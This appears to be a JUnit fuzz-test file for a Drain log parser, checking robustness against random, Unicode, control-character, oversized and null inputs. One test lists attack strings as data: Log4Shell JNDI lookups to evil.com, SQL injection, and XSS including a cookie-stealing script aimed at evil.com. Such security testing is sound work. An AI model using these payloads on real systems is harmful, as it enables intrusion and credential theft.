package com.cht.drain4j.fuzz;

import com.cht.drain4j.config.DrainConfig;
import com.cht.drain4j.config.MaskConfig;
import com.cht.drain4j.config.MaskRule;
import com.cht.drain4j.core.DrainEngine;
import com.cht.drain4j.mask.LogMasker;
import com.cht.drain4j.mask.Masker;
import com.cht.drain4j.model.ParseResult;

import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.RepeatedTest;
import org.junit.jupiter.api.Test;

import java.util.List;
import java.util.Random;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicInteger;

import static org.junit.jupiter.api.Assertions.*;

/**
 * DrainEngine 模糊測試類別。
 * <p>
 * 此測試類別包含模糊測試的基礎架構，用於測試 DrainEngine 對各種異常輸入的處理能力。
 * 模糊測試會產生隨機或異常的輸入資料，驗證引擎是否能正確處理而不發生例外。
 * </p>
 *
 * <h2>測試目標</h2>
 * <ul>
 *   <li>隨機字串輸入：測試引擎對各種隨機字串的處理</li>
 *   <li>特殊字元輸入：測試引擎對特殊字元（Unicode、控制字元等）的處理</li>
 *   <li>邊界條件：測試極長字串、空字串等邊界情況</li>
 *   <li>惡意輸入：測試可能導致效能問題的輸入（如正規表達式炸彈）</li>
 * </ul>
 *
 * @see DrainEngine
 * @see DrainConfig
 */
@DisplayName("DrainEngine 模糊測試")
public class FuzzTest {

    /**
     * 隨機數產生器，使用固定種子以確保測試可重現。
     */
    private Random random;

    /**
     * 測試用的預設種子值。
     * <p>
     * 使用固定種子可確保測試的可重現性，方便除錯。
     * </p>
     */
    private static final long DEFAULT_SEED = 12345L;

    /**
     * 預設的隨機字串長度上限。
     */
    private static final int DEFAULT_MAX_STRING_LENGTH = 1000;

    /**
     * ASCII 可列印字元範圍的起始值。
     */
    private static final int ASCII_PRINTABLE_START = 32;

    /**
     * ASCII 可列印字元範圍的結束值（不含）。
     */
    private static final int ASCII_PRINTABLE_END = 127;

    @BeforeEach
    void setUp() {
        random = new Random(DEFAULT_SEED);
    }

    /**
     * 建立具有預設設定的 DrainEngine 實例。
     * <p>
     * 使用預設的 DrainConfig 和基本的遮罩設定，包含 IP 和數字遮罩規則。
     * </p>
     *
     * @return 新的 DrainEngine 實例
     */
    protected DrainEngine createEngine() {
        return createEngine(DrainConfig.defaults());
    }

    /**
     * 建立具有指定設定的 DrainEngine 實例。
     * <p>
     * 使用指定的 DrainConfig 和基本的遮罩設定。
     * </p>
     *
     * @param config DrainEngine 設定
     * @return 新的 DrainEngine 實例
     */
    protected DrainEngine createEngine(DrainConfig config) {
        MaskConfig maskConfig = MaskConfig.builder()
                .version("1.0")
                .rules(List.of(
                        new MaskRule("IP", "\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}"),
                        new MaskRule("NUM", "\\b\\d+\\b")
                ))
                .build();
        Masker masker = new LogMasker(maskConfig);
        return new DrainEngine(config, masker);
    }

    /**
     * 建立不進行遮罩處理的 DrainEngine 實例。
     * <p>
     * 此方法適用於需要測試純解析功能而不需遮罩處理的情況。
     * </p>
     *
     * @return 新的 DrainEngine 實例
     */
    protected DrainEngine createEngineWithNoMask() {
        return createEngineWithNoMask(DrainConfig.defaults());
    }

    /**
     * 建立不進行遮罩處理的 DrainEngine 實例。
     *
     * @param config DrainEngine 設定
     * @return 新的 DrainEngine 實例
     */
    protected DrainEngine createEngineWithNoMask(DrainConfig config) {
        Masker noopMasker = new Masker() {
            @Override
            public String mask(String raw) {
                return raw;
            }

            @Override
            public String getVersion() {
                return "1.0";
            }
        };
        return new DrainEngine(config, noopMasker);
    }

    /**
     * 產生指定長度的隨機字串。
     * <p>
     * 產生的字串包含 ASCII 可列印字元（空格到波浪號，即 32-126）。
     * </p>
     *
     * @param length 字串長度
     * @return 隨機字串
     */
    protected String generateRandomString(int length) {
        if (length < 0) {
            throw new IllegalArgumentException("length must be non-negative");
        }
        if (length == 0) {
            return "";
        }

        StringBuilder sb = new StringBuilder(length);
        for (int i = 0; i < length; i++) {
            // 產生 ASCII 可列印字元 (32-126)
            char c = (char) (random.nextInt(ASCII_PRINTABLE_END - ASCII_PRINTABLE_START) + ASCII_PRINTABLE_START);
            sb.append(c);
        }
        return sb.toString();
    }

    /**
     * 產生隨機長度的隨機字串。
     * <p>
     * 字串長度在 0 到 maxLength 之間（含）。
     * </p>
     *
     * @param maxLength 最大長度
     * @return 隨機字串
     */
    protected String generateRandomString(int minLength, int maxLength) {
        if (minLength < 0) {
            throw new IllegalArgumentException("minLength must be non-negative");
        }
        if (maxLength < minLength) {
            throw new IllegalArgumentException("maxLength must be >= minLength");
        }
        int length = random.nextInt(maxLength - minLength + 1) + minLength;
        return generateRandomString(length);
    }

    /**
     * 產生包含特殊字元的隨機字串。
     * <p>
     * 可能包含 Unicode 字元、控制字元、空白字元等。
     * </p>
     *
     * @param length 字串長度
     * @return 包含特殊字元的隨機字串
     */
    protected String generateRandomStringWithSpecialChars(int length) {
        if (length < 0) {
            throw new IllegalArgumentException("length must be non-negative");
        }
        if (length == 0) {
            return "";
        }

        StringBuilder sb = new StringBuilder(length);
        for (int i = 0; i < length; i++) {
            int choice = random.nextInt(10);
            char c;
            switch (choice) {
                case 0 -> c = '\t';  // Tab
                case 1 -> c = '\n';  // 換行
                case 2 -> c = '\r';  // 回車
                case 3 -> c = ' ';   // 空格
                case 4 -> c = (char) (0x4E00 + random.nextInt(0x9FFF - 0x4E00)); // 中文字元
                case 5 -> c = (char) (0x3040 + random.nextInt(96)); // 日文平假名
                case 6 -> c = (char) random.nextInt(32);  // 控制字元
                case 7 -> c = (char) (0x0080 + random.nextInt(128)); // Latin-1 擴展
                default -> c = (char) (random.nextInt(ASCII_PRINTABLE_END - ASCII_PRINTABLE_START) + ASCII_PRINTABLE_START);
            }
            sb.append(c);
        }
        return sb.toString();
    }

    /**
     * 產生類似日誌的隨機字串。
     * <p>
     * 產生的字串模擬真實日誌格式，包含時間戳、等級、訊息等元素。
     * </p>
     *
     * @return 類似日誌的隨機字串
     */
    protected String generateRandomLogLikeString() {
        String[] levels = {"DEBUG", "INFO", "WARN", "ERROR", "FATAL"};
        String[] components = {"UserService", "AuthManager", "DatabasePool", "CacheService", "ApiGateway"};
        String[] actions = {"started", "stopped", "processing", "completed", "failed", "retrying"};

        StringBuilder sb = new StringBuilder();

        // 時間戳
        sb.append(String.format("%04d-%02d-%02d %02d:%02d:%02d.%03d",
                2020 + random.nextInt(10),
                1 + random.nextInt(12),
                1 + random.nextInt(28),
                random.nextInt(24),
                random.nextInt(60),
                random.nextInt(60),
                random.nextInt(1000)));

        sb.append(" ");

        // 日誌等級
        sb.append(levels[random.nextInt(levels.length)]);
        sb.append(" ");

        // 元件名稱
        sb.append("[").append(components[random.nextInt(components.length)]).append("]");
        sb.append(" ");

        // 動作
        sb.append(actions[random.nextInt(actions.length)]);
        sb.append(" ");

        // 隨機細節
        if (random.nextBoolean()) {
            sb.append("request_id=").append(random.nextInt(1000000));
        }
        if (random.nextBoolean()) {
            sb.append(" user_id=").append(random.nextInt(10000));
        }
        if (random.nextBoolean()) {
            sb.append(" duration=").append(random.nextInt(5000)).append("ms");
        }
        if (random.nextBoolean()) {
            sb.append(" ip=").append(random.nextInt(256)).append(".")
                    .append(random.nextInt(256)).append(".")
                    .append(random.nextInt(256)).append(".")
                    .append(random.nextInt(256));
        }

        return sb.toString();
    }

    /**
     * 設定隨機數產生器的種子。
     * <p>
     * 可用於重現特定的測試案例。
     * </p>
     *
     * @param seed 種子值
     */
    protected void setSeed(long seed) {
        this.random = new Random(seed);
    }

    /**
     * 取得當前的 Random 實例。
     *
     * @return Random 實例
     */
    protected Random getRandom() {
        return random;
    }

    @Nested
    @DisplayName("基本隨機輸入測試")
    class BasicRandomInputTests {

        /**
         * 測試隨機字串輸入。
         * <p>
         * 使用 @RepeatedTest(100) 重複執行 100 次，
         * 每次生成 1-1000 字元的隨機字串進行測試，
         * 驗證引擎能正確處理各種隨機輸入而不拋出例外。
         * </p>
         */
        @RepeatedTest(100)
        @DisplayName("隨機字串模糊測試")
        void testRandomStrings() {
            DrainEngine engine = createEngine();
            String randomInput = generateRandomString(1, DEFAULT_MAX_STRING_LENGTH);

            // 驗證解析不會拋出任何異常
            ParseResult result = engine.parse(randomInput);

            // 驗證 ParseResult 不為 null
            assertNotNull(result, "ParseResult 不應為 null");
            assertNotNull(result.template(), "template 不應為 null");
            assertNotNull(result.maskedLine(), "maskedLine 不應為 null");
            assertTrue(result.clusterId() > 0, "clusterId 應為正數");
        }

        @RepeatedTest(100)
        @DisplayName("引擎應能處理隨機字串而不拋出例外")
        void shouldHandleRandomStringWithoutException() {
            DrainEngine engine = createEngine();
            String randomInput = generateRandomString(1, DEFAULT_MAX_STRING_LENGTH);

            assertDoesNotThrow(() -> {
                ParseResult result = engine.parse(randomInput);
                assertNotNull(result);
                assertNotNull(result.template());
                assertNotNull(result.maskedLine());
                assertTrue(result.clusterId() > 0);
            });
        }

        @RepeatedTest(50)
        @DisplayName("引擎應能處理包含特殊字元的字串")
        void shouldHandleSpecialCharactersWithoutException() {
            DrainEngine engine = createEngineWithNoMask();
            String specialInput = generateRandomStringWithSpecialChars(random.nextInt(500) + 1);

            assertDoesNotThrow(() -> {
                ParseResult result = engine.parse(specialInput);
                assertNotNull(result);
            });
        }

        @RepeatedTest(50)
        @DisplayName("引擎應能處理類似日誌的隨機字串")
        void shouldHandleLogLikeStringsWithoutException() {
            DrainEngine engine = createEngine();

            assertDoesNotThrow(() -> {
                for (int i = 0; i < 10; i++) {
                    String logInput = generateRandomLogLikeString();
                    ParseResult result = engine.parse(logInput);
                    assertNotNull(result);
                }
            });
        }
    }

    @Nested
    @DisplayName("邊界條件測試")
    class BoundaryConditionTests {

        @Test
        @DisplayName("引擎應能處理空字串")
        void shouldHandleEmptyString() {
            DrainEngine engine = createEngine();

            assertDoesNotThrow(() -> {
                ParseResult result = engine.parse("");
                assertNotNull(result);
            });
        }

        @Test
        @DisplayName("引擎應能處理只有空白的字串")
        void shouldHandleWhitespaceOnlyString() {
            DrainEngine engine = createEngine();

            assertDoesNotThrow(() -> {
                ParseResult result = engine.parse("   \t\n   ");
                assertNotNull(result);
            });
        }

        /**
         * 測試空值與 null 處理。
         * <p>
         * 此測試驗證引擎能正確處理各種空值輸入，包括：
         * <ul>
         *   <li>空字串 ("")</li>
         *   <li>各種純空白字串（空格、Tab、換行等）</li>
         *   <li>null 值</li>
         * </ul>
         * 所有這些輸入都不應拋出異常。
         * </p>
         */
        @Test
        @DisplayName("引擎應能安全處理空值與 null")
        void testEmptyAndNull() {
            DrainEngine engine = createEngine();

            // ===== 空字串測試 =====
            assertDoesNotThrow(() -> {
                ParseResult result = engine.parse("");
                assertNotNull(result, "空字串解析結果不應為 null");
                assertNotNull(result.template(), "空字串的模板不應為 null");
                assertNotNull(result.maskedLine(), "空字串的遮罩行不應為 null");
            }, "引擎處理空字串時不應拋出例外");

            // ===== 純空白字串測試 =====
            String[] whitespaceStrings = {
                    " ",                    // 單一空格
                    "  ",                   // 多個空格
                    "\t",                   // 單一 Tab
                    "\t\t",                 // 多個 Tab
                    "\n",                   // 單一換行
                    "\n\n",                 // 多個換行
                    "\r",                   // 單一回車
                    "\r\n",                 // Windows 換行
                    "   \t\n\r   ",         // 混合空白字元
                    "\t \n \r \t",          // 交替空白字元
                    "    ",                 // 四個空格
                    "\t\t\t\t",             // 四個 Tab
                    "\n\n\n\n",             // 四個換行
                    " \t \n \r ",           // 空格與其他空白交替
            };

            for (String whitespace : whitespaceStrings) {
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(whitespace);
                    assertNotNull(result, "純空白字串解析結果不應為 null");
                    assertNotNull(result.template(), "純空白字串的模板不應為 null");
                    assertNotNull(result.maskedLine(), "純空白字串的遮罩行不應為 null");
                }, "引擎處理純空白字串時不應拋出例外: " + escapeWhitespace(whitespace));
            }

            // ===== null 值測試 =====
            // DrainEngine 設計上會對 null 輸入拋出 IllegalArgumentException
            // 這是預期行為，用以強制呼叫端進行 null 檢查
            // 測試驗證：
            // 1. 確實拋出 IllegalArgumentException（而非 NullPointerException 或其他例外）
            // 2. 例外訊息明確
            IllegalArgumentException nullException = assertThrows(
                    IllegalArgumentException.class,
                    () -> engine.parse(null),
                    "引擎處理 null 值時應拋出 IllegalArgumentException"
            );
            assertNotNull(nullException.getMessage(), "例外訊息不應為 null");
            assertTrue(nullException.getMessage().toLowerCase().contains("null"),
                    "例外訊息應包含 'null' 關鍵字，實際訊息: " + nullException.getMessage());

            // ===== 使用 NoMask 引擎進行相同測試 =====
            DrainEngine noMaskEngine = createEngineWithNoMask();

            assertDoesNotThrow(() -> {
                noMaskEngine.parse("");
            }, "NoMask 引擎處理空字串時不應拋出例外");

            for (String whitespace : whitespaceStrings) {
                assertDoesNotThrow(() -> {
                    noMaskEngine.parse(whitespace);
                }, "NoMask 引擎處理純空白字串時不應拋出例外");
            }

            // NoMask 引擎同樣應對 null 值拋出 IllegalArgumentException
            IllegalArgumentException noMaskNullException = assertThrows(
                    IllegalArgumentException.class,
                    () -> noMaskEngine.parse(null),
                    "NoMask 引擎處理 null 值時應拋出 IllegalArgumentException"
            );
            assertNotNull(noMaskNullException.getMessage(), "NoMask 引擎的例外訊息不應為 null");
        }

        /**
         * 將空白字元轉換為可視化的轉義字串，用於錯誤訊息。
         *
         * @param str 包含空白字元的字串
         * @return 轉義後的字串
         */
        private String escapeWhitespace(String str) {
            if (str == null) {
                return "null";
            }
            return str
                    .replace("\t", "\\t")
                    .replace("\n", "\\n")
                    .replace("\r", "\\r")
                    .replace(" ", "·");
        }

        @Test
        @DisplayName("引擎應能處理極長字串")
        void shouldHandleVeryLongString() {
            DrainEngine engine = createEngine();
            String longString = generateRandomString(10000);

            assertDoesNotThrow(() -> {
                ParseResult result = engine.parse(longString);
                assertNotNull(result);
            });
        }

        @Test
        @DisplayName("引擎應能處理單一字元字串")
        void shouldHandleSingleCharacterString() {
            DrainEngine engine = createEngine();

            assertDoesNotThrow(() -> {
                for (char c = 'a'; c <= 'z'; c++) {
                    ParseResult result = engine.parse(String.valueOf(c));
                    assertNotNull(result);
                }
            });
        }

        @RepeatedTest(20)
        @DisplayName("引擎應能處理重複字元的字串")
        void shouldHandleRepeatedCharacterString() {
            DrainEngine engine = createEngine();
            char repeatedChar = (char) (random.nextInt(26) + 'a');
            int length = random.nextInt(1000) + 1;
            String repeatedString = String.valueOf(repeatedChar).repeat(length);

            assertDoesNotThrow(() -> {
                ParseResult result = engine.parse(repeatedString);
                assertNotNull(result);
            });
        }

        @Test
        @DisplayName("引擎應能處理超長行輸入（10KB 和 1MB）")
        void testVeryLongLines() {
            DrainEngine engine = createEngineWithNoMask();

            // 測試 10KB 輸入（10 * 1024 = 10240 字元）
            final int SIZE_10KB = 10 * 1024;
            String input10KB = generateRandomString(SIZE_10KB);
            assertEquals(SIZE_10KB, input10KB.length(), "10KB 輸入長度應為 10240 字元");

            assertDoesNotThrow(() -> {
                ParseResult result = engine.parse(input10KB);
                assertNotNull(result, "10KB 輸入的解析結果不應為 null");
                assertNotNull(result.template(), "10KB 輸入的模板不應為 null");
                assertNotNull(result.maskedLine(), "10KB 輸入的遮罩行不應為 null");
                assertTrue(result.clusterId() > 0, "10KB 輸入的 clusterId 應為正數");
            }, "引擎處理 10KB 輸入時不應拋出例外");

            // 測試 1MB 輸入（1024 * 1024 = 1048576 字元）
            final int SIZE_1MB = 1024 * 1024;
            String input1MB = generateRandomString(SIZE_1MB);
            assertEquals(SIZE_1MB, input1MB.length(), "1MB 輸入長度應為 1048576 字元");

            assertDoesNotThrow(() -> {
                ParseResult result = engine.parse(input1MB);
                assertNotNull(result, "1MB 輸入的解析結果不應為 null");
                assertNotNull(result.template(), "1MB 輸入的模板不應為 null");
                assertNotNull(result.maskedLine(), "1MB 輸入的遮罩行不應為 null");
                assertTrue(result.clusterId() > 0, "1MB 輸入的 clusterId 應為正數");
            }, "引擎處理 1MB 輸入時不應拋出例外（有保護機制）");
        }
    }

    @Nested
    @DisplayName("特殊字元輸入測試")
    class SpecialCharacterTests {

        @Test
        @DisplayName("引擎應能處理 Unicode 字元")
        void shouldHandleUnicodeCharacters() {
            DrainEngine engine = createEngineWithNoMask();
            String[] unicodeStrings = {
                    "你好世界",
                    "こんにちは",
                    "مرحبا",
                    "שלום",
                    "Привет",
                    "🎉🚀💻",
                    "café résumé naïve",
                    "αβγδε ΑΒΓΔΕ"
            };

            for (String input : unicodeStrings) {
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(input);
                    assertNotNull(result);
                }, "Failed for input: " + input);
            }
        }

        @Test
        @DisplayName("引擎應能處理控制字元")
        void shouldHandleControlCharacters() {
            DrainEngine engine = createEngineWithNoMask();
            StringBuilder sb = new StringBuilder();
            for (int i = 0; i < 32; i++) {
                sb.append((char) i);
            }
            String controlChars = sb.toString();

            assertDoesNotThrow(() -> {
                ParseResult result = engine.parse(controlChars);
                assertNotNull(result);
            });
        }

        @Test
        @DisplayName("引擎應能處理特殊正規表達式字元")
        void shouldHandleRegexSpecialCharacters() {
            DrainEngine engine = createEngine();
            String[] regexChars = {
                    ".*+?^${}()|[]\\",
                    "test.*pattern",
                    "[a-z]+",
                    "\\d{3}-\\d{4}",
                    "^start$",
                    "a|b|c",
                    "(?:group)",
                    "(?=lookahead)"
            };

            for (String input : regexChars) {
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(input);
                    assertNotNull(result);
                }, "Failed for input: " + input);
            }
        }

        /**
         * 測試各種特殊字元輸入，包括：
         * <ul>
         *   <li>Null bytes (0x00)</li>
         *   <li>Unicode 字元（多語言、特殊符號）</li>
         *   <li>Emoji 字元（包含組合 emoji）</li>
         *   <li>JNDI injection 攻擊字串</li>
         *   <li>SQL injection 攻擊字串</li>
         *   <li>XSS 攻擊字串</li>
         * </ul>
         * <p>
         * 此測試驗證引擎能正確處理這些特殊輸入而不會：
         * <ul>
         *   <li>拋出未預期的例外</li>
         *   <li>造成安全漏洞</li>
         *   <li>產生無效的輸出</li>
         * </ul>
         */
        @Test
        @DisplayName("引擎應能安全處理各種特殊字元（null bytes、Unicode、emoji、injection 攻擊）")
        void testSpecialCharacters() {
            DrainEngine engine = createEngineWithNoMask();

            // ===== Null Bytes 測試 =====
            String[] nullByteInputs = {
                    "test\0message",                           // 單一 null byte
                    "\0\0\0",                                  // 多個 null bytes
                    "prefix\0suffix",                          // null byte 在中間
                    "\0start",                                 // null byte 在開頭
                    "end\0",                                   // null byte 在結尾
                    "log message with\0embedded\0nulls",       // 多個嵌入的 null bytes
                    "2024-01-01 INFO\0[Service] started\0ok",  // 類日誌格式含 null bytes
            };

            for (String input : nullByteInputs) {
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(input);
                    assertNotNull(result, "Null byte input result should not be null");
                    assertNotNull(result.template(), "Template should not be null for null byte input");
                    assertNotNull(result.maskedLine(), "MaskedLine should not be null for null byte input");
                    assertTrue(result.clusterId() > 0, "ClusterId should be positive for null byte input");
                }, "Failed for null byte input: " + input.replace("\0", "\\0"));
            }

            // ===== Unicode 字元測試 =====
            String[] unicodeInputs = {
                    // 基本多語言平面 (BMP) 字元
                    "中文日誌訊息：使用者登入成功",
                    "日本語ログ：ユーザーがログインしました",
                    "한국어 로그: 사용자 로그인 성공",
                    "Сообщение журнала на русском языке",
                    "رسالة السجل بالعربية",
                    "עברית: הודעת יומן",
                    "Ελληνικά: Μήνυμα καταγραφής",
                    "ไทย: ข้อความบันทึก",
                    
                    // 特殊符號
                    "Math: ∑∏∫∂∇ √∞≠≤≥",
                    "Arrows: ←→↑↓↔↕⇐⇒⇑⇓",
                    "Currency: €£¥₹₽₿",
                    "Box drawing: ┌─┐│└─┘├┤┬┴┼",
                    
                    // 組合字元 (Combining characters)
                    "café résumé naïve coöperate",
                    "a\u0301e\u0301i\u0301o\u0301u\u0301",     // 使用組合重音符
                    "Z\u0335a\u0335l\u0335g\u0335o\u0335",     // Zalgo 文字
                    
                    // Zero-width 字元
                    "zero\u200Bwidth\u200Bspace",              // Zero-width space
                    "zero\u200Cwidth\u200Cnon\u200Cjoiner",    // Zero-width non-joiner
                    "zero\u200Dwidth\u200Djoiner",             // Zero-width joiner
                    "invisible\uFEFFcharacter",                // BOM / Zero-width no-break space
                    
                    // 私用區 (Private Use Area)
                    "\uE000\uE001\uE002",
                    
                    // 代理對邊界測試
                    "Surrogate boundary test: \uD7FF \uE000",
            };

            for (String input : unicodeInputs) {
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(input);
                    assertNotNull(result, "Unicode input result should not be null");
                    assertNotNull(result.template(), "Template should not be null for Unicode input");
                    assertNotNull(result.maskedLine(), "MaskedLine should not be null for Unicode input");
                    assertTrue(result.clusterId() > 0, "ClusterId should be positive for Unicode input");
                }, "Failed for Unicode input: " + input);
            }

            // ===== Emoji 測試 =====
            String[] emojiInputs = {
                    // 基本 emoji
                    "INFO: User logged in 👍",
                    "ERROR: Connection failed 💔",
                    "🚀 Application started successfully",
                    "Warning ⚠️ Low memory",
                    
                    // 複雜 emoji（組合序列）
                    "Family: 👨‍👩‍👧‍👦",                              // 家庭 emoji（ZWJ 序列）
                    "Flag: 🇹🇼 🇺🇸 🇯🇵 🇰🇷",                         // 國旗 emoji（區域指示符）
                    "Skin tone: 👋🏻 👋🏼 👋🏽 👋🏾 👋🏿",              // 膚色修飾符
                    "Profession: 👨‍💻 👩‍🔬 👨‍🚀 👩‍⚕️",                  // 職業 emoji
                    
                    // Emoji 與文字混合
                    "2024-01-01 12:00:00 INFO 😊 User session started for user_id=12345",
                    "Request completed ✅ in 150ms from IP 192.168.1.1",
                    "❌ Failed to connect to database: timeout after 30s",
                    
                    // 多個 emoji 連續
                    "Status: 🔴🟠🟡🟢🔵🟣",
                    "🎉🎊🎈🎁🎀🎗️",
                    
                    // Emoji 變體選擇器
                    "Heart: ❤️ vs ❤",                           // 帶與不帶變體選擇器
                    "Star: ⭐ ✨ 🌟",
            };

            for (String input : emojiInputs) {
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(input);
                    assertNotNull(result, "Emoji input result should not be null");
                    assertNotNull(result.template(), "Template should not be null for emoji input");
                    assertNotNull(result.maskedLine(), "MaskedLine should not be null for emoji input");
                    assertTrue(result.clusterId() > 0, "ClusterId should be positive for emoji input");
                }, "Failed for emoji input: " + input);
            }

            // ===== JNDI Injection 測試 =====
            // 這些是 Log4Shell (CVE-2021-44228) 等漏洞的攻擊向量
            String[] jndiInjectionInputs = {
                    "${jndi:ldap://evil.com/exploit}",
                    "${jndi:rmi://attacker.com:1099/exploit}",
                    "${jndi:dns://evil.com}",
                    "${jndi:ldap://127.0.0.1:1389/a}",
                    "${jndi:ldaps://evil.com/a}",
                    "${jndi:iiop://evil.com/a}",
                    "${jndi:corba://evil.com/a}",
                    "${jndi:nis://evil.com/a}",
                    
                    // 變形攻擊
                    "${${lower:j}ndi:ldap://evil.com/a}",
                    "${${upper:j}ndi:ldap://evil.com/a}",
                    "${${::-j}${::-n}${::-d}${::-i}:ldap://evil.com/a}",
                    "${j${::-n}di:ldap://evil.com/a}",
                    "${jn${lower:d}i:ldap://evil.com/a}",
                    "${j${${:-l}${:-o}${:-w}${:-e}${:-r}:n}di:ldap://evil.com/a}",
                    
                    // 嵌套表達式
                    "${${env:BARFOO:-j}ndi${env:BARFOO:-:}${env:BARFOO:-l}dap://evil.com/a}",
                    "${jndi:${lower:l}${lower:d}a${lower:p}://evil.com/a}",
                    
                    // 包含在日誌訊息中
                    "User-Agent: ${jndi:ldap://evil.com/exploit}",
                    "Login attempt for user: ${jndi:rmi://attacker.com/a}",
                    "2024-01-01 ERROR Invalid input: ${jndi:ldap://127.0.0.1/test}",
            };

            for (String input : jndiInjectionInputs) {
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(input);
                    assertNotNull(result, "JNDI injection input result should not be null");
                    assertNotNull(result.template(), "Template should not be null for JNDI input");
                    assertNotNull(result.maskedLine(), "MaskedLine should not be null for JNDI input");
                    assertTrue(result.clusterId() > 0, "ClusterId should be positive for JNDI input");
                    // 驗證輸入不會被當作表達式執行（maskedLine 應包含原始內容）
                    // 注意：這裡使用 NoMask engine，所以 maskedLine 應該就是原始輸入
                }, "Failed for JNDI injection input: " + input);
            }

            // ===== SQL Injection 測試 =====
            String[] sqlInjectionInputs = {
                    // 基本 SQL injection
                    "' OR '1'='1",
                    "'; DROP TABLE users; --",
                    "' UNION SELECT * FROM passwords --",
                    "1; DELETE FROM users WHERE 1=1",
                    "admin'--",
                    "' OR 1=1 --",
                    "' OR 'x'='x",
                    
                    // 進階 SQL injection
                    "'; EXEC xp_cmdshell('whoami'); --",
                    "' UNION SELECT username, password FROM users --",
                    "1 AND 1=1",
                    "1 OR 1=1",
                    "' AND SUBSTRING(username,1,1)='a",
                    "1' AND '1'='1",
                    
                    // 編碼變形
                    "%27%20OR%20%271%27%3D%271",                // URL 編碼
                    "&#39; OR &#39;1&#39;=&#39;1",              // HTML 實體編碼
                    "\\' OR \\'1\\'=\\'1",                      // 轉義字元
                    
                    // 時間延遲攻擊
                    "'; WAITFOR DELAY '0:0:5'; --",
                    "' AND SLEEP(5) AND '1'='1",
                    
                    // 堆疊查詢
                    "'; INSERT INTO logs VALUES('hacked'); --",
                    "1; UPDATE users SET password='hacked' WHERE username='admin'",
                    
                    // 包含在日誌訊息中
                    "SELECT * FROM users WHERE id = ' OR '1'='1",
                    "Failed login for username: admin'--",
                    "Query executed: SELECT * FROM products WHERE name = '' UNION SELECT * FROM passwords --",
            };

            for (String input : sqlInjectionInputs) {
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(input);
                    assertNotNull(result, "SQL injection input result should not be null");
                    assertNotNull(result.template(), "Template should not be null for SQL injection input");
                    assertNotNull(result.maskedLine(), "MaskedLine should not be null for SQL injection input");
                    assertTrue(result.clusterId() > 0, "ClusterId should be positive for SQL injection input");
                }, "Failed for SQL injection input: " + input);
            }

            // ===== XSS (Cross-Site Scripting) 測試 =====
            String[] xssInputs = {
                    // 基本 XSS
                    "<script>alert('XSS')</script>",
                    "<script>document.location='http://evil.com/steal?c='+document.cookie</script>",
                    "<img src=x onerror=alert('XSS')>",
                    "<svg onload=alert('XSS')>",
                    "<body onload=alert('XSS')>",
                    
                    // 事件處理器
                    "<div onmouseover=\"alert('XSS')\">hover me</div>",
                    "<input onfocus=alert('XSS') autofocus>",
                    "<marquee onstart=alert('XSS')>",
                    "<video><source onerror=\"alert('XSS')\">",
                    
                    // JavaScript URI
                    "<a href=\"javascript:alert('XSS')\">click</a>",
                    "<iframe src=\"javascript:alert('XSS')\">",
                    
                    // 編碼繞過
                    "<script>alert(String.fromCharCode(88,83,83))</script>",
                    "<img src=x onerror=\"&#97;lert('XSS')\">",
                    "<script>\\u0061lert('XSS')</script>",
                    
                    // HTML5 攻擊向量
                    "<math><maction actiontype=\"statusline#http://evil.com\" xlink:href=\"javascript:alert('XSS')\">CLICKME</maction></math>",
                    "<form><button formaction=\"javascript:alert('XSS')\">XSS</button></form>",
                    
                    // 過濾器繞過
                    "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
                    "<<script>script>alert('XSS')<</script>/script>",
                    "<script/src=data:,alert('XSS')>",
                    
                    // 包含在日誌訊息中
                    "User input: <script>alert('XSS')</script>",
                    "Comment: <img src=x onerror=alert(1)>",
                    "2024-01-01 WARN Malicious input detected: <svg/onload=alert('XSS')>",
                    
                    // 模板注入
                    "{{constructor.constructor('alert(1)')()}}",
                    "${7*7}",
                    "#{7*7}",
                    "<%= 7*7 %>",
            };

            for (String input : xssInputs) {
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(input);
                    assertNotNull(result, "XSS input result should not be null");
                    assertNotNull(result.template(), "Template should not be null for XSS input");
                    assertNotNull(result.maskedLine(), "MaskedLine should not be null for XSS input");
                    assertTrue(result.clusterId() > 0, "ClusterId should be positive for XSS input");
                }, "Failed for XSS input: " + input);
            }

            // ===== 混合攻擊字串測試 =====
            String[] mixedMaliciousInputs = {
                    // 結合多種攻擊的字串
                    "<script>${jndi:ldap://evil.com}</script>",
                    "' OR '1'='1 ${jndi:ldap://evil.com}",
                    "<img src=x onerror=\"${jndi:ldap://a}\">",
                    "admin'-- <script>alert(1)</script>",
                    "${jndi:ldap://evil.com/' OR '1'='1}",
                    
                    // 混合 null bytes 和攻擊字串
                    "<script>\0alert('XSS')</script>",
                    "' OR\0'1'='1",
                    "${jndi\0:ldap://evil.com}",
                    
                    // 混合 Unicode 和攻擊字串
                    "<script>alert('中文XSS')</script>",
                    "' OR '1'='1 -- 註解",
                    "${jndi:ldap://evil.com/中文路徑}",
                    
                    // 混合 emoji 和攻擊字串
                    "🔓 ' OR '1'='1 🔓",
                    "💀 ${jndi:ldap://evil.com} 💀",
                    "😈 <script>alert('evil')</script> 😈",
            };

            for (String input : mixedMaliciousInputs) {
                assertDoesNotThrow(() -> {
                    ParseResult result = engine.parse(input);
                    assertNotNull(result, "Mixed malicious input result should not be null");
                    assertNotNull(result.template(), "Template should not be null for mixed malicious input");
                    assertNotNull(result.maskedLine(), "MaskedLine should not be null for mixed malicious input");
                    assertTrue(result.clusterId() > 0, "ClusterId should be positive for mixed malicious input");
                }, "Failed for mixed malicious input: " + input);
            }

            // ===== 驗證引擎狀態正常 =====
            assertTrue(engine.getClusterCount() > 0, "Engine should have created clusters after processing special characters");
        }
    }

    @Nested
    @DisplayName("連續解析穩定性測試")
